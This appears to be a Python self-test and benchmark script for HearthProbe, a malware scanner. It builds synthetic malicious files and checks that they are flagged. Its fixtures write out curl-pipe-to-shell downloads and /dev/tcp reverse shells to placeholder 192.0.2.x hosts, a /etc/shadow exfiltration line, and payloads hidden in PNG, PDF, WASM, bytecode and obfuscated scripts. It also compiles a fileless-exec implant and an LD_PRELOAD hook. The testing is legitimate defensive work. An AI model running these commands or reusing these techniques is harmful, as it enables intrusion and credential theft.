#!/usr/bin/env python3
"""
Comprehensive self-test & real `/usr/bin` FPR/throughput benchmark for HearthProbe.
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import json
import os
import py_compile
import random
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import zipfile
import zlib

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import hearthprobe as hp


def _make_minimal_png(extra_chunks: list[tuple[bytes, bytes]] | None = None, overlay: bytes = b"") -> bytes:
    def chunk(ctype: bytes, data: bytes) -> bytes:
        crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)

    sig = b"\x89PNG\r\n\x1a\n"
    ihdr = chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
    idat = chunk(b"IDAT", zlib.compress(b"\x00\xff\x00\x00"))
    mid = b"".join(chunk(ct, cd) for ct, cd in (extra_chunks or []))
    iend = chunk(b"IEND", b"")
    return sig + ihdr + idat + mid + iend + overlay


def _make_minimal_pdf(extra_body: bytes = b"", overlay: bytes = b"") -> bytes:
    body = (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\n"
        + extra_body
        + b"xref\n0 1\n0000000000 65535 f \n"
        b"trailer << /Size 1 /Root 1 0 R >>\nstartxref\n0\n%%EOF\n"
        + overlay
    )
    return body


def _make_wasm(imports: list[tuple[str, str]], data_segs: list[bytes]) -> bytes:
    def uleb(v: int) -> bytes:
        out = bytearray()
        while True:
            b = v & 0x7F
            v >>= 7
            if v:
                out.append(b | 0x80)
            else:
                out.append(b)
                break
        return bytes(out)

    def sec(sid: int, payload: bytes) -> bytes:
        return bytes([sid]) + uleb(len(payload)) + payload

    out = bytearray(b"\x00asm\x01\x00\x00\x00")
    # Type section: 1 func type () -> ()
    out += sec(1, uleb(1) + b"\x60\x00\x00")
    if imports:
        imp_b = bytearray(uleb(len(imports)))
        for mod, fld in imports:
            mb, fb = mod.encode(), fld.encode()
            imp_b += uleb(len(mb)) + mb + uleb(len(fb)) + fb + b"\x00" + uleb(0)
        out += sec(2, bytes(imp_b))
    if data_segs:
        dat_b = bytearray(uleb(len(data_segs)))
        for seg in data_segs:
            # passive data segment mode=1
            dat_b += uleb(1) + uleb(len(seg)) + seg
        out += sec(11, bytes(dat_b))
    return bytes(out)


def _assert(cond: bool, msg: str) -> None:
    if not cond:
        raise AssertionError(f"FAILED: {msg}")


def run_all_tests() -> None:
    core = hp.get_native_core()
    tmp = tempfile.mkdtemp(prefix="hp_test_")
    passed = 0

    try:
        # -----------------------------------------------------------------
        # 1. Tier 1 C11 Info-Theory Profiler
        # -----------------------------------------------------------------
        e_zero = core.analyze_entropy(b"\x00" * 4096)
        _assert(e_zero["h_global"] == 0.0 and e_zero["null_ratio"] == 1.0, f"zero entropy: {e_zero}")

        rng = random.Random(1337)
        rand_buf = bytes(rng.getrandbits(8) for _ in range(8192))
        e_rand = core.analyze_entropy(rand_buf)
        _assert(e_rand["h_global"] > 7.9, f"rand entropy too low: {e_rand}")
        _assert(abs(e_rand["chi2_zscore"]) < 4.0, f"rand chi2_z out of range: {e_rand}")
        _assert(e_rand["markov_mutual_info"] < 1.5, f"rand MI unexpected: {e_rand}")

        diluted = (b"\x00" * 4096) + rand_buf[:4096]
        e_dil = core.analyze_entropy(diluted)
        _assert(e_dil["h_global"] < 5.2 and e_dil["h_win_max"] > 7.5 and e_dil["h_cliff_max"] > 4.0,
                f"dilution cliff failed: {e_dil}")
        passed += 1
        print("[PASS] 1. Tier 1 C11 Info-Theory Profiler (Shannon, sliding 1KiB/512B, chi2, Markov KL)")

        # -----------------------------------------------------------------
        # 2. Tier 2 C11 x86-64 Syscall & Backward Abstract Dataflow + 1-Hop Wrappers
        # -----------------------------------------------------------------
        # Direct + Folded + Push/Pop + mprotect(PROT_EXEC)
        code_direct_fold = bytearray()
        # mov eax, 319; syscall  (memfd_create)
        code_direct_fold += b"\xb8" + struct.pack("<I", 319) + b"\x0f\x05\xc3"
        # Folded: mov eax, 0x16a; xor eax, 0x55; syscall  -> 319 (memfd_create)
        code_direct_fold += b"\xb8" + struct.pack("<I", 0x16a) + b"\x35" + struct.pack("<I", 0x55) + b"\x0f\x05\xc3"
        # Folded via shift + lea: mov ecx, 161; lea eax, [rcx + rcx]; syscall -> 322 (execveat)
        code_direct_fold += b"\xb9" + struct.pack("<I", 161) + b"\x8d\x04\x09\x0f\x05\xc3"
        # Shellcode push 59; pop rax; syscall -> 59 (execve)
        code_direct_fold += b"\x6a\x3b\x58\x0f\x05\xc3"
        # mprotect with RDX=7 (PROT_READ|WRITE|EXEC): mov edx, 7; mov eax, 10; syscall
        code_direct_fold += b"\xba\x07\x00\x00\x00\xb8\x0a\x00\x00\x00\x0f\x05\xc3"
        # int 0x80: mov eax, 11; int 0x80
        code_direct_fold += b"\xb8\x0b\x00\x00\x00\xcd\x80\xc3"
        # False 0f 05 inside immediate: mov eax, 0x0000050f; ret
        code_direct_fold += b"\xb8\x0f\x05\x00\x00\xc3"

        sc1 = core.extract_x86_64_syscalls(bytes(code_direct_fold), 0x401000)
        nrs1 = {(e["nr"], bool(e["flags"] & hp.HP_SC_FLAG_INT80)): e for e in sc1["entries"]}
        _assert((319, False) in nrs1 and (nrs1[(319, False)]["flags"] & hp.HP_SC_FLAG_FOLDED), f"memfd fold missing: {sc1}")
        _assert((322, False) in nrs1 and (nrs1[(322, False)]["flags"] & hp.HP_SC_FLAG_FOLDED), f"execveat lea fold missing: {sc1}")
        _assert((59, False) in nrs1 and (nrs1[(59, False)]["flags"] & hp.HP_SC_FLAG_FOLDED), f"push/pop execve missing: {sc1}")
        _assert((10, False) in nrs1 and nrs1[(10, False)].get("arg_rdx") == 7, f"mprotect rdx=7 missing: {sc1}")
        _assert((11, True) in nrs1, f"int 0x80 execve missing: {sc1}")
        _assert(sc1["total_syscall_sites"] == 5, f"false 0f 05 in imm was not filtered: {sc1}")

        # 1-Hop Syscall Wrapper Test (both SysV RDI wrapper AND Go RegABI RAX wrapper)
        wcode = bytearray()
        # Wrapper A at offset 0: endbr64; mov rax, rdi; mov rdi, rsi; syscall; ret
        off_w_sysv = len(wcode)
        wcode += b"\xf3\x0f\x1e\xfa\x48\x89\xf8\x48\x89\xf7\x0f\x05\xc3\x90\x90\x90"
        # Wrapper B at offset 16 (Go RegABI: RAX untouched): mov rdi, rbx; syscall; ret
        off_w_go = len(wcode)
        wcode += b"\x48\x89\xdf\x0f\x05\xc3\x90\x90"
        # Caller 1: mov edi, 319; call Wrapper A
        wcode += b"\xbf" + struct.pack("<I", 319)
        rel1 = off_w_sysv - (len(wcode) + 5)
        wcode += b"\xe8" + struct.pack("<i", rel1)
        # Caller 2: mov edi, 101 (ptrace); call Wrapper A
        wcode += b"\xbf" + struct.pack("<I", 101)
        rel2 = off_w_sysv - (len(wcode) + 5)
        wcode += b"\xe8" + struct.pack("<i", rel2)
        # Caller 3: mov eax, 321 (bpf); call Wrapper B
        wcode += b"\xb8" + struct.pack("<I", 321)
        rel3 = off_w_go - (len(wcode) + 5)
        wcode += b"\xe8" + struct.pack("<i", rel3) + b"\xc3"

        sc_w = core.extract_x86_64_syscalls(bytes(wcode), 0x402000)
        wnrs = {e["nr"]: e for e in sc_w["entries"]}
        _assert(319 in wnrs and (wnrs[319]["flags"] & hp.HP_SC_FLAG_WRAPPER_1HOP), f"1-hop SysV 319 failed: {sc_w}")
        _assert(101 in wnrs and (wnrs[101]["flags"] & hp.HP_SC_FLAG_WRAPPER_1HOP), f"1-hop SysV 101 failed: {sc_w}")
        _assert(321 in wnrs and (wnrs[321]["flags"] & hp.HP_SC_FLAG_WRAPPER_1HOP), f"1-hop Go 321 failed: {sc_w}")
        passed += 1
        print("[PASS] 2. Tier 2 C11 x86-64 Decoder, Constant-Folding Dataflow & 1-Hop Wrappers")

        # -----------------------------------------------------------------
        # 3. Tier 3A C11 Cryptanalysis (1B XOR, Multi-Byte IoC XOR, CBC, Linear Roll, Add, Rot)
        # -----------------------------------------------------------------
        script_pt = (
            b"#!/bin/bash\n"
            b"# staged loader payload\n"
            b"curl -s http://192.0.2.10/stage2.sh | /bin/bash\n"
            b"cat /etc/shadow | base64 > /tmp/.cache_out\n"
            b"python3 -c 'import socket,os; os.system(\"/bin/sh\")'\n"
        ) * 3

        # 3a. Single-byte XOR
        ct_1b = bytes(b ^ 0x5A for b in script_pt)
        c1 = core.xor_cryptanalyze(ct_1b)
        _assert(c1 and c1[0]["method_name"] == "XOR_1B" and c1[0]["key_bytes"] == b"\x5a", f"1B XOR failed: {c1}")

        # 3b. Multi-byte XOR (4B, 16B, 32B)
        for key in (b"K9!x", b"HearthKey2026!@#", b"SuperSecret32ByteRepeatingXorKey"):
            ct_mb = bytes(script_pt[i] ^ key[i % len(key)] for i in range(len(script_pt)))
            cmb = core.xor_cryptanalyze(ct_mb)
            _assert(cmb and cmb[0]["method_name"] == "XOR_MULTIBYTE" and cmb[0]["key_bytes"] == key,
                    f"Multi-byte XOR len={len(key)} failed: {cmb}")

        # 3c. CBC-XOR: c[i] = p[i] ^ c[i-1] ^ k
        k_cbc = 0x37
        ct_cbc = bytearray(len(script_pt))
        ct_cbc[0] = script_pt[0] ^ k_cbc
        for i in range(1, len(script_pt)):
            ct_cbc[i] = script_pt[i] ^ ct_cbc[i - 1] ^ k_cbc
        ccbc = core.xor_cryptanalyze(bytes(ct_cbc))
        _assert(ccbc and ccbc[0]["method_name"] == "CBC_XOR" and ccbc[0]["param"] == k_cbc, f"CBC-XOR failed: {ccbc}")

        # 3d. Linear Rolling XOR: c[i] = p[i] ^ ((0x13 + i * 7) & 0xff)
        ct_lin = bytes(script_pt[i] ^ ((0x13 + i * 7) & 0xFF) for i in range(len(script_pt)))
        clin = core.xor_cryptanalyze(ct_lin)
        _assert(clin and clin[0]["method_name"] == "LINEAR_ROLL", f"Linear roll XOR failed: {clin}")

        # 3e. Additive Caesar: (p[i] + 23) & 0xff
        ct_add = bytes((b + 23) & 0xFF for b in script_pt)
        cadd = core.xor_cryptanalyze(ct_add)
        _assert(cadd and cadd[0]["method_name"] == "ADDITIVE" and cadd[0]["param"] == 23, f"Additive failed: {cadd}")

        # 3f. Bitwise Rotate: rol8(p[i], 3)
        ct_rot = bytes(((b << 3) | (b >> 5)) & 0xFF for b in script_pt)
        crot = core.xor_cryptanalyze(ct_rot)
        _assert(crot and crot[0]["method_name"] == "ROTATE" and crot[0]["param"] == 3, f"Rotate failed: {crot}")

        # 3g. Pure random bytes -> ZERO false positive keys!
        crand = core.xor_cryptanalyze(rand_buf[:4096])
        _assert(len(crand) == 0, f"Hallucinated key on random bytes: {crand}")

        # 3h. 16-byte XORed real ELF64 binary -> recovered with ELF magic!
        with open("/bin/true", "rb") as tf:
            real_elf = tf.read()[:16384]
        ekey = b"\xde\xad\xbe\xef\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\xcc"
        ct_elf = bytes(real_elf[i] ^ ekey[i % 16] for i in range(len(real_elf)))
        celf = core.xor_cryptanalyze(ct_elf)
        _assert(celf and celf[0]["magic_name"] == "ELF" and celf[0]["key_bytes"] == ekey, f"16B XOR ELF failed: {celf}")
        passed += 1
        print("[PASS] 3. Tier 3A C11 Cryptanalysis (1B, 4/16/32B IoC XOR, ELF-XOR, CBC, Roll, Add, Rot, 0-FP rand)")

        # -----------------------------------------------------------------
        # 4. Tier 0 Offline dpkg Provenance + usrmerge
        # -----------------------------------------------------------------
        rootfs = os.path.join(tmp, "rootfs")
        os.makedirs(os.path.join(rootfs, "usr", "bin"), exist_ok=True)
        os.makedirs(os.path.join(rootfs, "usr", "sbin"), exist_ok=True)
        os.makedirs(os.path.join(rootfs, "home", "alice"), exist_ok=True)
        os.makedirs(os.path.join(rootfs, "var", "lib", "dpkg", "info"), exist_ok=True)
        os.symlink("usr/bin", os.path.join(rootfs, "bin"))
        os.symlink("usr/sbin", os.path.join(rootfs, "sbin"))

        good_bin = os.path.join(rootfs, "usr", "bin", "goodtool")
        shutil.copy2("/bin/true", good_bin)
        good_md5 = hashlib.md5(open(good_bin, "rb").read()).hexdigest()

        tampered_bin = os.path.join(rootfs, "usr", "bin", "badtool")
        shutil.copy2("/bin/true", tampered_bin)
        with open(tampered_bin, "ab") as f:
            f.write(b"\x90" * 16)

        ghost_bin = os.path.join(rootfs, "usr", "sbin", "ghost_implant")
        shutil.copy2("/bin/true", ghost_bin)

        user_txt = os.path.join(rootfs, "home", "alice", "notes.txt")
        with open(user_txt, "w") as f:
            f.write("Ordinary benign user notes.\n")

        with open(os.path.join(rootfs, "var", "lib", "dpkg", "status"), "w") as f:
            f.write(
                "Package: testpkg\nStatus: install ok installed\n"
                "Architecture: amd64\nVersion: 1.0-1\n\n"
            )
        with open(os.path.join(rootfs, "var", "lib", "dpkg", "info", "testpkg.md5sums"), "w") as f:
            f.write(f"{good_md5}  bin/goodtool\n")
            f.write(f"{good_md5}  usr/bin/badtool\n")

        oracle = hp.RootfsProvenanceOracle(rootfs)
        r_good = hp.scan_file(os.path.join(rootfs, "bin", "goodtool"), rootfs_oracle=oracle)
        r_tamp = hp.scan_file(tampered_bin, rootfs_oracle=oracle)
        r_ghost = hp.scan_file(ghost_bin, rootfs_oracle=oracle)
        r_user = hp.scan_file(user_txt, rootfs_oracle=oracle)
        _assert(r_good["tier0_provenance"]["class"] == "VERIFIED_PKG" and r_good["verdict"] == "CLEAN", f"good pkg: {r_good}")
        _assert(r_tamp["tier0_provenance"]["class"] == "TAMPERED_PKG" and r_tamp["verdict"] == "CRITICAL_COMPROMISE", f"tampered pkg: {r_tamp}")
        _assert(r_ghost["tier0_provenance"]["class"] == "GHOST_SYS_BIN" and r_ghost["verdict"] == "HIGH_RISK", f"ghost bin: {r_ghost}")
        _assert(r_user["tier0_provenance"]["class"] == "UNPACKAGED" and r_user["verdict"] == "CLEAN", f"user txt: {r_user}")
        passed += 1
        print("[PASS] 4. Tier 0 Offline dpkg Provenance Oracle (usrmerge, VERIFIED/TAMPERED/GHOST/UNPACKAGED)")

        # -----------------------------------------------------------------
        # 5. Compiled Stripped Static C Implant + LD_PRELOAD Hook + Benign $ORIGIN vs /tmp RUNPATH
        # -----------------------------------------------------------------
        static_src = os.path.join(tmp, "implant.c")
        static_bin = os.path.join(tmp, "implant_static_stripped")
        with open(static_src, "w") as f:
            f.write(r"""
static long my_sys(long nr, long a1, long a2) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "0"(nr), "D"(a1), "S"(a2) : "rcx", "r11", "memory");
    return ret;
}
void _start(void) {
    long fd = my_sys(319, 0, 0);        /* memfd_create via 1-hop wrapper */
    long r;
    long obf_nr = 0x117;
    __asm__ volatile("xor $0x55, %0; syscall" : "=a"(r) : "0"(obf_nr), "D"(fd), "S"(0) : "rcx", "r11"); /* 0x117^0x55 = 322 execveat */
    my_sys(60, 0, 0);
}
""")
        subprocess.run(["gcc", "-O2", "-nostdlib", "-static", "-s", static_src, "-o", static_bin], check=True)
        r_imp = hp.scan_file(static_bin)
        _assert(r_imp["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"Static stripped implant missed: {r_imp}")
        _assert("CAP_COMBO_FILELESS_EXEC" in r_imp["tier2_capabilities"]["capability_graph"]["high_risk_combos"],
                f"Fileless combo missed: {r_imp['tier2_capabilities']}")

        # LD_PRELOAD interposition .so
        hook_src = os.path.join(tmp, "hook.c")
        hook_so = os.path.join(tmp, "libhook.so")
        with open(hook_src, "w") as f:
            f.write(r"""
#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
struct dirent *readdir(DIR *dirp) {
    struct dirent *(*orig)(DIR *) = dlsym(RTLD_NEXT, "readdir");
    return orig ? orig(dirp) : 0;
}
""")
        subprocess.run(["gcc", "-O2", "-shared", "-fPIC", hook_src, "-o", hook_so, "-ldl"], check=True)
        r_hook = hp.scan_file(hook_so)
        _assert("ELF_INTERPOSITION_HOOK_LIB" in r_hook["tier1_structural"]["anomalies"]
                and r_hook["verdict"] in ("SUSPICIOUS", "HIGH_RISK", "CRITICAL_COMPROMISE"),
                f"Interposition hook missed: {r_hook}")

        # Benign $ORIGIN RUNPATH vs Suspicious /tmp RUNPATH
        benign_src = os.path.join(tmp, "hello.c")
        benign_origin = os.path.join(tmp, "hello_origin")
        bad_rpath = os.path.join(tmp, "hello_tmp_rpath")
        with open(benign_src, "w") as f:
            f.write('#include <stdio.h>\nint main(void){ puts("hello"); return 0; }\n')
        subprocess.run(["gcc", "-O2", "-Wl,-rpath,$ORIGIN/../lib", benign_src, "-o", benign_origin], check=True)
        subprocess.run(["gcc", "-O2", "-Wl,-rpath,/tmp/evil", benign_src, "-o", bad_rpath], check=True)
        r_orig = hp.scan_file(benign_origin)
        r_badrp = hp.scan_file(bad_rpath)
        _assert(r_orig["verdict"] == "CLEAN", f"Benign $ORIGIN FP: {r_orig}")
        _assert("ELF_SUSPICIOUS_RUNPATH" in r_badrp["tier1_structural"]["anomalies"] and r_badrp["verdict"] != "CLEAN",
                f"/tmp RUNPATH missed: {r_badrp}")
        passed += 1
        print("[PASS] 5. Stripped Static ELF Implant, LD_PRELOAD Interposer & $ORIGIN vs /tmp RUNPATH")

        # -----------------------------------------------------------------
        # 6. Containers, Polyglots, Overlays, Bombs & Malformed ELF Resilience
        # -----------------------------------------------------------------
        # Clean PNG vs PNG+ZIP polyglot vs PNG zTXt payload
        p_clean = os.path.join(tmp, "clean.png")
        with open(p_clean, "wb") as f:
            f.write(_make_minimal_png())
        _assert(hp.scan_file(p_clean)["verdict"] == "CLEAN", "Clean PNG FP!")

        zip_buf_path = os.path.join(tmp, "inner.zip")
        with zipfile.ZipFile(zip_buf_path, "w") as zf:
            zf.writestr("stage.sh", "#!/bin/sh\ncurl http://192.0.2.1/x | sh\n")
        zip_bytes = open(zip_buf_path, "rb").read()

        p_poly = os.path.join(tmp, "poly_png_zip.png")
        with open(p_poly, "wb") as f:
            f.write(_make_minimal_png(overlay=zip_bytes))
        r_ppoly = hp.scan_file(p_poly)
        _assert("POLYGLOT_PNG_ZIP" in r_ppoly["tier1_structural"]["anomalies"]
                and r_ppoly["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"PNG+ZIP missed: {r_ppoly}")

        p_ztxt = os.path.join(tmp, "ztxt.png")
        ztxt_data = b"Comment\x00\x00" + zlib.compress(b"#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.5/4444 0>&1\n")
        with open(p_ztxt, "wb") as f:
            f.write(_make_minimal_png(extra_chunks=[(b"zTXt", ztxt_data)]))
        r_ztxt = hp.scan_file(p_ztxt)
        _assert("PNG_SUSPICIOUS_ZTXT_PAYLOAD" in r_ztxt["tier1_structural"]["anomalies"]
                and r_ztxt["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"PNG zTXt missed: {r_ztxt}")

        # Clean PDF vs PDF with EmbeddedFile FlateDecode + overlay
        pdf_clean = os.path.join(tmp, "clean.pdf")
        with open(pdf_clean, "wb") as f:
            f.write(_make_minimal_pdf())
        _assert(hp.scan_file(pdf_clean)["verdict"] == "CLEAN", "Clean PDF FP!")

        pdf_bad = os.path.join(tmp, "bad.pdf")
        flate_sh = zlib.compress(b"#!/bin/sh\ncurl http://192.0.2.1/p | bash\n")
        emb_obj = (
            b"3 0 obj << /Type /EmbeddedFile /Filter /FlateDecode /Length "
            + str(len(flate_sh)).encode() + b" >>\nstream\n" + flate_sh + b"\nendstream\nendobj\n"
        )
        with open(pdf_bad, "wb") as f:
            f.write(_make_minimal_pdf(extra_body=emb_obj, overlay=b"\n" + b"#!/bin/sh\nrm -rf $0\n" * 4))
        r_pdf = hp.scan_file(pdf_bad)
        _assert(r_pdf["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"PDF embedded+overlay missed: {r_pdf}")

        # ZIP with duplicate Central Directory entry + non-zero preamble
        dup_zip = os.path.join(tmp, "dup.zip")
        with zipfile.ZipFile(dup_zip, "w") as zf:
            zf.writestr("config.txt", "benign")
            zf.writestr("config.txt", "shadowed")
        raw_dup = b"PREAMBLE_STUFF_HIDDEN_0123456789" + open(dup_zip, "rb").read()
        # Shift CD offset & local offsets in raw_dup by len(preamble) to keep valid ZIP structure
        shift = 32
        eocd_pos = raw_dup.rfind(b"PK\x05\x06")
        cd_sz, cd_off = struct.unpack_from("<II", raw_dup, eocd_pos + 12)
        ba = bytearray(raw_dup)
        struct.pack_into("<I", ba, eocd_pos + 16, cd_off + shift)
        # Update local header offsets inside CD
        p = cd_off + shift
        while p < cd_off + shift + cd_sz and ba[p:p + 4] == b"PK\x01\x02":
            fnl, exl, cml = struct.unpack_from("<HHH", ba, p + 28)
            lo = struct.unpack_from("<I", ba, p + 42)[0]
            struct.pack_into("<I", ba, p + 42, lo + shift)
            p += 46 + fnl + exl + cml
        with open(dup_zip, "wb") as f:
            f.write(ba)
        r_dzip = hp.scan_file(dup_zip)
        _assert("ZIP_DUPLICATE_ENTRY_SHADOWING" in r_dzip["tier1_structural"]["anomalies"]
                and "ZIP_NONZERO_PREAMBLE" in r_dzip["tier1_structural"]["anomalies"], f"ZIP dup/preamble missed: {r_dzip}")

        # Decompression Bomb (Gzip 10 MiB zeros -> ~10 KiB compressed -> 1000:1 ratio!)
        bomb_gz = os.path.join(tmp, "bomb.gz")
        with gzip.open(bomb_gz, "wb") as gf:
            gf.write(b"\x00" * (10 * 1024 * 1024))
        r_bomb = hp.scan_file(bomb_gz)
        _assert(r_bomb["verdict"] == "INCOMPLETE_GAP" and r_bomb["exit_code"] == 2
                and "RESILIENCE_DECOMPRESSION_BOMB" in r_bomb["coverage_gaps"], f"Gzip bomb failed: {r_bomb}")

        # Malformed ELF (64-bit e_shoff overflow) -> RESILIENCE_ELF_MALFORMED_HEADER + INCOMPLETE_GAP
        bad_elf = os.path.join(tmp, "malformed.elf")
        ehdr = bytearray(64)
        ehdr[0:4] = b"\x7fELF"
        ehdr[4:7] = b"\x02\x01\x01"
        struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, 2, 62, 1, 0, 0, 0xFFFFFFFFFFFFFFF0, 0, 64, 56, 0, 64, 10, 0)
        with open(bad_elf, "wb") as f:
            f.write(ehdr)
        r_melf = hp.scan_file(bad_elf)
        _assert(r_melf["verdict"] == "INCOMPLETE_GAP" and r_melf["exit_code"] == 2
                and "RESILIENCE_ELF_MALFORMED_HEADER" in r_melf["coverage_gaps"], f"Malformed ELF failed: {r_melf}")
        passed += 1
        print("[PASS] 6. Polyglots, Overlays, ZIP Shadowing, Gzip Bomb & Malformed ELF Resilience")

        # -----------------------------------------------------------------
        # 7. Tier 2 Multi-Language Bytecode (WASM, Safe Iterative .pyc, .luac)
        # -----------------------------------------------------------------
        wasm_bad = os.path.join(tmp, "implant.wasm")
        xor_data = bytes(b ^ 0x33 for b in b"#!/bin/sh\ncurl http://192.0.2.9/a | sh\n")
        with open(wasm_bad, "wb") as f:
            f.write(_make_wasm([("env", "exec_cmd"), ("wasi_snapshot_preview1", "sock_accept")], [xor_data]))
        r_wasm = hp.scan_file(wasm_bad)
        _assert(r_wasm["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"WASM implant missed: {r_wasm}")

        pyc_src = os.path.join(tmp, "evil_mod.py")
        with open(pyc_src, "w") as f:
            b64p = base64.b64encode(b"import os; os.system('/bin/sh')").decode()
            f.write(f"import base64, socket\nexec(base64.b64decode('{b64p}'))\n")
        pyc_file = py_compile.compile(pyc_src, cfile=os.path.join(tmp, "evil_mod.pyc"))
        r_pyc = hp.scan_file(pyc_file)
        _assert(r_pyc["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"PYC backdoor missed: {r_pyc}")

        luac_file = os.path.join(tmp, "evil.luac")
        with open(luac_file, "wb") as f:
            f.write(b"\x1bLua\x54\x00\x19\x93\r\n\x1a\n" + b"\x00\x04os.execute\x00curl http://192.0.2.1/a | /bin/sh\x00")
        r_luac = hp.scan_file(luac_file)
        _assert(r_luac["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"LUAC backdoor missed: {r_luac}")
        passed += 1
        print("[PASS] 7. Tier 2 Multi-Language Bytecode Inspectors (WASM+XOR Data, Safe .pyc, .luac)")

        # -----------------------------------------------------------------
        # 8. Tier 3 Multi-Layer Peeler (5 layers) & Multi-Language Script IR
        # -----------------------------------------------------------------
        # 5-layer nested payload: Base64 -> Gzip -> Zlib -> Hex -> Base64
        inner_sh = b"#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.7/9001 0>&1\n"
        l1 = base64.b64encode(inner_sh)
        l2 = l1.hex().encode()
        l3 = zlib.compress(l2)
        l4 = gzip.compress(l3)
        l5 = base64.b64encode(l4)
        p_5l = os.path.join(tmp, "five_layers.txt")
        with open(p_5l, "wb") as f:
            f.write(l5)
        r_5l = hp.scan_file(p_5l)
        _assert(r_5l["tier3_deobf"]["max_depth_reached"] >= 5
                and r_5l["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"5-layer peeler failed: {r_5l}")

        # Obfuscated Bash (var concat + $IFS)
        p_bash = os.path.join(tmp, "obf.sh")
        with open(p_bash, "w") as f:
            f.write('#!/bin/bash\na="cu"; b="rl"\n$a$b${IFS}http://192.0.2.1/s | sh\n')
        r_bash = hp.scan_file(p_bash)
        _assert(r_bash["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"Obf Bash missed: {r_bash}")

        # Obfuscated Python (AST getattr + chr() chain)
        p_py = os.path.join(tmp, "obf.py")
        cmd_codes = [ord(c) for c in "import os; os.system('curl http://192.0.2.1/x | sh')"]
        with open(p_py, "w") as f:
            f.write(f'fn = getattr(__builtins__, "ex" + "ec")\ns = "".join([chr(x) for x in {cmd_codes}])\nfn(s)\n')
        r_py = hp.scan_file(p_py)
        _assert(r_py["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"Obf Python AST missed: {r_py}")

        # Obfuscated Perl (pack H*)
        p_pl = os.path.join(tmp, "obf.pl")
        hx_cmd = b"curl http://192.0.2.1/x | /bin/sh".hex()
        with open(p_pl, "w") as f:
            f.write(f'#!/usr/bin/perl\nmy $c = pack("H*", "{hx_cmd}");\nsystem($c);\n')
        r_pl = hp.scan_file(p_pl)
        _assert(r_pl["verdict"] in ("HIGH_RISK", "CRITICAL_COMPROMISE"), f"Obf Perl missed: {r_pl}")

        # RFC 8259 JSON & Bidi Path Sanitization
        bidi_file = os.path.join(tmp, "doc_\u202efdp.sh")
        with open(bidi_file, "w") as f:
            f.write("#!/bin/sh\necho hello\n")
        r_bidi = hp.scan_file(bidi_file)
        jstr = hp.strict_json_dumps(r_bidi)
        parsed = json.loads(jstr)
        _assert("PATH_UNICODE_BIDI_SPOOF" in parsed["tier1_structural"]["anomalies"]
                and "path_raw_hex" in parsed, f"Bidi path sanitize failed: {parsed}")
        passed += 1
        print("[PASS] 8. Tier 3 5-Layer Peeler, Multi-Lang Script IR (Bash/Py/Perl) & RFC 8259 Path Hygiene")

        # -----------------------------------------------------------------
        # 9. Real-World Ubuntu /usr/bin Sanity Benchmark (50+ files)
        # -----------------------------------------------------------------
        usr_bin_files = []
        for fn in sorted(os.listdir("/usr/bin")):
            fp = os.path.join("/usr/bin", fn)
            try:
                st = os.lstat(fp)
                if os.path.isfile(fp) and not os.path.islink(fp) and st.st_size > 0:
                    usr_bin_files.append(fp)
            except OSError:
                continue
        # Deterministic diverse sample of 50 real /usr/bin binaries & scripts
        step = max(1, len(usr_bin_files) // 50)
        sample_50 = usr_bin_files[::step][:50]

        # Test A: Unpackaged mode (NO --rootfs, hardest possible FPR test!)
        t0 = time.monotonic()
        fp_no_rootfs = []
        total_bytes = 0
        for fp in sample_50:
            total_bytes += os.path.getsize(fp)
            r = hp.scan_file(fp, rootfs_oracle=None)
            # Validate strict RFC 8259 JSON on every output
            json.loads(hp.strict_json_dumps(r))
            if r["verdict"] not in ("CLEAN", "INCOMPLETE_GAP"):
                fp_no_rootfs.append((fp, r["verdict"], r["posterior_p"], r["logit_breakdown"]))
        dt_no_rootfs = time.monotonic() - t0

        # Test B: With offline dpkg rootfs oracle (`--rootfs /`)
        t_or0 = time.monotonic()
        live_oracle = hp.RootfsProvenanceOracle("/")
        dt_oracle = (time.monotonic() - t_or0) * 1000.0
        t1 = time.monotonic()
        fp_with_rootfs = []
        for fp in sample_50:
            r = hp.scan_file(fp, rootfs_oracle=live_oracle)
            if r["verdict"] not in ("CLEAN", "INCOMPLETE_GAP"):
                fp_with_rootfs.append((fp, r["verdict"], r["posterior_p"], r["tier0_provenance"]["class"]))
        dt_with_rootfs = time.monotonic() - t1

        mb_scanned = total_bytes / (1024 * 1024)
        print(
            f"[BENCH] 9. Real /usr/bin ({len(sample_50)} files, {mb_scanned:.2f} MiB):\n"
            f"        Without --rootfs: {len(fp_no_rootfs)}/{len(sample_50)} alerts "
            f"({dt_no_rootfs*1000:.1f} ms total, {dt_no_rootfs*1000/len(sample_50):.2f} ms/file, "
            f"{mb_scanned/max(dt_no_rootfs, 1e-6):.1f} MiB/s)\n"
            f"        With --rootfs /:  {len(fp_with_rootfs)}/{len(sample_50)} alerts "
            f"(oracle load {dt_oracle:.1f} ms; scan {dt_with_rootfs*1000:.1f} ms, "
            f"{dt_with_rootfs*1000/len(sample_50):.2f} ms/file)"
        )
        if fp_no_rootfs:
            print("        Unpackaged alerts detail:", fp_no_rootfs[:5])
        if fp_with_rootfs:
            print("        Rootfs alerts detail:", fp_with_rootfs[:5])
